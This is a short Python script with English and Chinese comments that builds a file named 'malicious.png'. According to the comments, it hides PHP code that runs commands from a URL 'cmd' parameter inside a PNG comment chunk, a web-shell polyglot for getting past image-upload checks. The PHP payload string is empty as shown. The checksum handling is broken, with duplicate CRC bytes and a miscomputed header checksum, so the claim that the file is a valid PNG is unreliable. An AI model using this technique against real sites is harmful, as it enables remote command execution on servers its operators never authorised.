import struct, zlib

def create_malicious_png(output_file):
    # Create the PNG file header (identifies it as a PNG)  
    # 创建 PNG 文件头（标识为 PNG 文件）  
    png_header = b'\x89PNG\r\n\x1a\n'

    # Define image properties (1x1 pixel, basic settings)  
    # 定义图像属性（1x1 像素，基本设置）  
    ihdr = b'\x00\x00\x00\x0D' + b'IHDR' + struct.pack('>I', 1) + struct.pack('>I', 1) + b'\x08\x02\x00\x00\x00' + b'\x00\x00\x00\x00'

    # PHP code to run commands from a URL parameter (cmd)  
    # PHP 代码，用于从 URL 参数（cmd）执行命令  
    php_code = b''

    # Embed PHP code in a PNG comment section  
    # 将 PHP 代码嵌入 PNG 的注释部分  
    text_data = b'comment\0' + php_code
    text = struct.pack('>I', len(text_data)) + b'tEXt' + text_data + b'\x00\x00\x00\x00'

    # Add minimal image data (compressed)  
    # 添加最小的图像数据（压缩后）  
    compressed_data = zlib.compress(b'\x00')
    idat = struct.pack('>I', len(compressed_data)) + b'IDAT' + compressed_data + b'\x00\x00\x00\x00'

    # End of PNG file  
    # PNG 文件结束标记  
    iend = b'\x00\x00\x00\x00IEND\xAE\x42\x60\x82'

    # Calculate checksums to make the PNG valid  
    # 计算校验和以确保 PNG 文件有效  
    def crc(chunk, data): return struct.pack('>I', zlib.crc32(chunk + data) & 0xFFFFFFFF)
    ihdr += crc(b'IHDR', ihdr[8:16])
    text += crc(b'tEXt', text_data)
    idat += crc(b'IDAT', compressed_data)

    # Write all parts to a file named 'malicious.png'  
    # 将所有部分写入名为 'malicious.png' 的文件  
    with open(output_file, 'wb') as f:
        f.write(png_header + ihdr + text + idat + iend)
        
create_malicious_png('malicious.png')